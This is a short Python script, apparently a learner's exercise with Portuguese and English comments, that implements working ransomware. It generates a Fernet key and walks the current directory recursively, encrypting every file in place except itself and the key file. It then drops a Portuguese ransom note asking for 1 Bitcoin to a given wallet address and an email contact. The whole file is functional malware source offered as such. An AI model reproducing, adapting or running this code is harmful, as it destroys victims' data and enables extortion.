from ast import Return
from cryptography.fernet import Fernet
import os   

#1 Generate a key and save it to a file
def generate_key():
    key = Fernet.generate_key()
    with open("key.key", "wb") as key_file:
        key_file.write(key)

#2 Load the key from the file
def load_key():
    return  open("key.key", "rb").read()

#3 Encrypt the files in the specified directory
def encrypt_files(arquivo, key):
    fernet = Fernet(key)
    with open(arquivo, "rb") as file:
        dados = file.read()
    encrypted_data = fernet.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(encrypted_data)

#4 Msarch for files in the specified directory and encrypt them
def search_arquive(directory):
    Lista = []
    for raiz, _, arquivos in os.walk(directory):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "Rannsoware.py" and not nome.endswith(".key"):
                Lista.append(caminho)
    return Lista

#5 mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados! Para recuperá-los, siga as instruções abaixo:\n")
        f.write("1. Envie um email para: suporte@ransomware.com\n")
        f.write("2. Pague o valor de 1 Bitcoin para o endereço: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa\n")
        f.write("3. Aguarde instruções de descriptografia.\n")

#6 Main function to execute the ransomware
def main():
    generate_key()
    key = load_key()
    arquivos_para_criptografar = search_arquive(".")
    for arquivo in arquivos_para_criptografar:
        encrypt_files(arquivo, key)
    criar_mensagem_resgate()
    print("Ransomware executado com sucesso!")



if __name__ == "__main__":    main()
